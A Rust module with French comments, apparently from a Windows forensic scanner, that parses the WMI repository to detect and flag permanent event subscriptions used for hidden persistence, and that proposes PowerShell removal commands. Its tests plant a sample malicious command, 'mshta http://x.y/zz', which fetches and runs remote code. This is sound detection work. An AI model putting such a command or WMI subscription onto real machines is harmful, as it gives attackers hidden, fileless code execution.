//! Abonnements WMI permanents : « quand ceci arrive, lance cela », sans fichier au démarrage ni
//! tâche visible. Presque personne n'en crée, sauf les outils de constructeurs… et des malwares.
//!
//! La base (`OBJECTS.DATA`) n'a pas de format documenté. On ne la décode pas en entier : on
//! cherche les liens filtre → action, uniquement dans des enregistrements vivants (page en
//! service selon `MAPPINGx.MAP`, position donnée par la table de la page). Le reste est du vide
//! non effacé, où traînent d'anciens abonnements.

use crate::alert::{Alert, Level};
use crate::fix::Fix;
use crate::{Cat, Item, Machine, child_ci, descend_ci};
use std::collections::HashSet;
use std::path::Path;

const PAGE: usize = 8192;

fn u32_at(d: &[u8], o: usize) -> Option<u32> {
    Some(u32::from_le_bytes(d.get(o..o + 4)?.try_into().ok()?))
}

/// Pages en service, d'après la carte la plus récente. `None` : cartes illisibles.
fn live_pages(repo: &Path, pages: usize) -> Option<HashSet<usize>> {
    let mut best: Option<((u32, u32), HashSet<usize>)> = None;
    for n in 1..=3 {
        let Some(d) = child_ci(repo, &format!("MAPPING{n}.MAP")).and_then(|p| std::fs::read(p).ok()) else { continue };
        if u32_at(&d, 0) != Some(0xABCD) || u32_at(&d, 16)? as usize != pages {
            continue;
        }
        let (rank, count) = ((u32_at(&d, 4)?, u32_at(&d, 8)?), u32_at(&d, 20)? as usize);
        let set: Option<HashSet<usize>> = (0..count).map(|i| u32_at(&d, 24 + i * 24).map(|p| p as usize)).collect();
        if best.as_ref().is_none_or(|b| rank > b.0) {
            best = Some((rank, set?));
        }
    }
    best.map(|b| b.1)
}

/// Enregistrements d'une page (la partie qui s'y trouve).
fn records(page: &[u8]) -> Vec<&[u8]> {
    let mut v = Vec::new();
    for i in 0..PAGE / 16 {
        let (Some(id), Some(off), Some(size)) = (u32_at(page, i * 16), u32_at(page, i * 16 + 4), u32_at(page, i * 16 + 8)) else { break };
        if id == 0 && off == 0 && size == 0 {
            break;
        }
        let (off, size) = (off as usize, size as usize);
        if off < 16 || off >= page.len() || size == 0 {
            break; // pas une table : suite d'un gros enregistrement
        }
        v.push(&page[off..page.len().min(off + size)]);
    }
    v
}

/// Emplacement affiché de ces lignes.
pub(crate) const PLACE: &str = "Abonnement WMI";

fn find(d: &[u8], pat: &[u8], from: usize) -> Option<usize> {
    d.get(from..)?.windows(pat.len()).position(|w| w == pat).map(|p| p + from)
}

/// Textes d'un enregistrement : latin-1 ou UTF-16, d'au moins 3 caractères.
fn strings(d: &[u8]) -> Vec<String> {
    let mut v = Vec::new();
    let ok = |c: u16| (0x20..0x7F).contains(&c) || matches!(c, 9 | 10 | 13) || (0xA0..0x250).contains(&c);
    let mut i = 0;
    while i < d.len() {
        let wide: Vec<u16> = d[i..].chunks_exact(2).map(|c| u16::from_le_bytes([c[0], c[1]])).take_while(|&c| ok(c)).collect();
        if wide.len() >= 3 && d[i + 1] == 0 {
            v.push(String::from_utf16_lossy(&wide));
            i += wide.len() * 2;
            continue;
        }
        let n = d[i..].iter().take_while(|&&b| ok(b as u16)).count();
        if n >= 3 && d.get(i + n) == Some(&0) {
            v.push(d[i..i + n].iter().map(|&b| b as char).collect());
        }
        i += n + 1;
    }
    v
}

#[derive(Debug, PartialEq, Clone)]
struct Sub {
    kind: String,
    name: String,
    filter: String,
    /// Ce que contient l'action (commande, script…), puis la condition.
    action: Vec<String>,
    query: String,
}

/// `…EventConsumer.Name="x"` : (type, nom)
fn binding(t: &str) -> Option<(String, String)> {
    let (l, r) = t.split_once("EventConsumer.Name=\"")?;
    let kind: String = l.chars().rev().take_while(|c| c.is_ascii_alphanumeric() || *c == '_').collect::<Vec<_>>().into_iter().rev().collect();
    Some((format!("{kind}EventConsumer"), r.split('"').next()?.to_string()))
}

fn subscriptions(data: &[u8], live: Option<&HashSet<usize>>) -> Vec<Sub> {
    // seuls ces enregistrements comptent, sur 15 à 100 Mo
    let mut keep: Vec<&[u8]> = Vec::new();
    for (n, page) in data.chunks(PAGE).enumerate() {
        if live.is_some_and(|l| !l.contains(&n)) || find(page, b"EventConsumer\0", 0).or_else(|| find(page, b"__EventFilter", 0)).or_else(|| find(page, b"EventConsumer.Name=", 0)).is_none() {
            continue;
        }
        keep.extend(records(page));
    }
    let texts: Vec<Vec<String>> = keep.iter().map(|r| strings(r)).collect();
    // une instance commence par le nom de sa classe ; les définitions de classe ont autre chose avant
    let instance = |class: &str, name: &str| {
        texts.iter().find_map(|t| {
            let i = t.iter().position(|s| s == class)?;
            let rest = &t[i + 1..];
            rest.iter().any(|s| s == name).then(|| rest.iter().filter(|s| *s != name).cloned().collect::<Vec<_>>())
        })
    };
    let mut out: Vec<Sub> = Vec::new();
    for t in texts.iter().filter(|t| t.iter().any(|s| s == "__FilterToConsumerBinding")) {
        let Some((kind, name)) = t.iter().find_map(|s| binding(s)) else { continue };
        let filter = t.iter().find_map(|s| s.split_once("__EventFilter.Name=\"").map(|x| x.1.split('"').next().unwrap_or("").to_string())).unwrap_or_default();
        if out.iter().any(|o| o.kind == kind && o.name == name && o.filter == filter) {
            continue;
        }
        let action = instance(&kind, &name).unwrap_or_default();
        let query = instance("__EventFilter", &filter).unwrap_or_default().into_iter().find(|s| s.trim_start().to_lowercase().starts_with("select")).unwrap_or_default();
        out.push(Sub { kind, name, filter, action, query });
    }
    out
}

pub(crate) fn items(m: &Machine, out: &mut Vec<Item>, gaps: &mut Vec<String>) {
    let Some(vol) = &m.st.vol else { return };
    let Some(wbem) = descend_ci(vol, &["Windows", "System32", "wbem", "Repository"]) else { return };
    // Windows XP range la base un cran plus bas
    let repo = child_ci(&wbem, "FS").unwrap_or(wbem);
    let Some(p) = child_ci(&repo, "OBJECTS.DATA") else { return };
    crate::progress::at(&p);
    let d = match std::fs::metadata(&p).map(|m| m.len()) {
        Ok(n) if n <= 1 << 30 => match std::fs::read(&p) {
            Ok(d) => d,
            Err(e) => return gaps.push(format!("abonnements WMI illisibles : {e}")),
        },
        _ => return gaps.push("abonnements WMI non examinés (base trop grande)".into()),
    };
    if d.len() < PAGE || d.len() % PAGE != 0 {
        return gaps.push("abonnements WMI non examinés (base de format inconnu)".into());
    }
    let live = live_pages(&repo, d.len() / PAGE);
    for s in subscriptions(&d, live.as_ref()) {
        let text = s.action.join(" · ");
        // livrés avec Windows
        let own = s.kind == "NTEventLogEventConsumer" && s.name == "SCM Event Log Consumer"
            || s.name == "BVTConsumer" && s.action.first().is_some_and(|a| a == "cscript KernCap.vbs");
        let runs = matches!(s.kind.as_str(), "CommandLineEventConsumer" | "ActiveScriptEventConsumer");
        let mut alerts = vec![match s.kind.as_str() {
            "CommandLineEventConsumer" => Alert { level: Level::Warn, why: "lance une commande quand un événement se produit, sans apparaître au démarrage ni dans les tâches".into() },
            "ActiveScriptEventConsumer" => Alert { level: Level::Strong, why: "exécute un script stocké dans WMI, sans aucun fichier : presque jamais légitime".into() },
            _ => Alert { level: Level::Info, why: "réagit à un événement, sans lancer de programme".into() },
        }];
        if live.is_none() && runs {
            alerts.push(Alert { level: Level::Info, why: "carte de la base illisible : c'est peut-être le reste d'un abonnement supprimé".into() });
        }
        if own {
            alerts.clear();
        }
        out.push(Item {
            cat: Cat::Hijacks,
            location: PLACE.into(),
            name: s.name.clone(),
            command: if text.is_empty() { s.kind.clone() } else { text.chars().take(600).collect() },
            state: s.kind.clone(),
            details: [("Déclenché par", s.query.clone()), ("Filtre", s.filter.clone())].into_iter().filter(|x| !x.1.is_empty()).map(|(k, v)| (k.to_string(), v)).collect(),
            alerts,
            standard: own,
            fix: Fix::no(&format!(
                "à retirer dans Windows, PowerShell administrateur : Get-CimInstance -Namespace root/subscription -ClassName __FilterToConsumerBinding | Where-Object {{ $_.Consumer.Name -eq '{0}' }} | Remove-CimInstance ; Get-CimInstance -Namespace root/subscription -ClassName {1} | Where-Object Name -eq '{0}' | Remove-CimInstance",
                s.name.replace('\'', "''"),
                s.kind
            )),
            ..Default::default()
        });
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    /// Vraies bases : WMI_REPOS=flare-wmi/python-cim/tests/repos/win7
    #[test]
    fn vraies_bases() {
        let Ok(dir) = std::env::var("WMI_REPOS") else { return };
        for r in std::fs::read_dir(dir).unwrap().flatten().map(|e| e.path()) {
            let d = std::fs::read(r.join("OBJECTS.DATA")).unwrap();
            let live = live_pages(&r, d.len() / PAGE);
            assert!(live.as_ref().is_some_and(|l| l.len() > 100), "carte lue");
            let s = subscriptions(&d, live.as_ref());
            println!("{} : {s:#?}", r.display());
            assert_eq!(s.len(), 2);
            let b = s.iter().find(|s| s.name == "BVTConsumer").unwrap();
            assert_eq!((b.action[0].as_str(), b.filter.as_str()), ("cscript KernCap.vbs", "BVTFilter"));
            assert!(b.query.to_lowercase().starts_with("select"));
            // le même abonnement, avec une commande malveillante de même longueur
            let mut bad = d.clone();
            let (a, b) = (b"cscript KernCap.vbs", b"mshta http://x.y/zz");
            let mut o = 0;
            while let Some(p) = find(&bad, a, o) {
                bad[p..p + a.len()].copy_from_slice(b);
                o = p + 1;
            }
            assert!(subscriptions(&bad, live.as_ref()).iter().any(|s| s.action.first().is_some_and(|c| c.starts_with("mshta"))));
        }
    }

    #[test]
    fn hors_table_ignore() {
        // un enregistrement déclaré, et le même texte dans le vide de la page
        let rec = b"\0__FilterToConsumerBinding\0\0CommandLineEventConsumer.Name=\"vivant\"\0\0__EventFilter.Name=\"f\"\0";
        let dead = b"\0__FilterToConsumerBinding\0\0CommandLineEventConsumer.Name=\"efface\"\0\0__EventFilter.Name=\"f\"\0";
        let mut p = vec![0u8; PAGE];
        for (o, v) in [(0, 7u32), (4, 100), (8, rec.len() as u32), (12, 1)] {
            p[o..o + 4].copy_from_slice(&v.to_le_bytes());
        }
        p[100..100 + rec.len()].copy_from_slice(rec);
        p[1000..1000 + dead.len()].copy_from_slice(dead);
        let s = subscriptions(&p, None);
        assert_eq!(s.iter().map(|s| s.name.as_str()).collect::<Vec<_>>(), ["vivant"]);
        assert!(subscriptions(&p, Some(&HashSet::new())).is_empty(), "page hors service");
    }
}
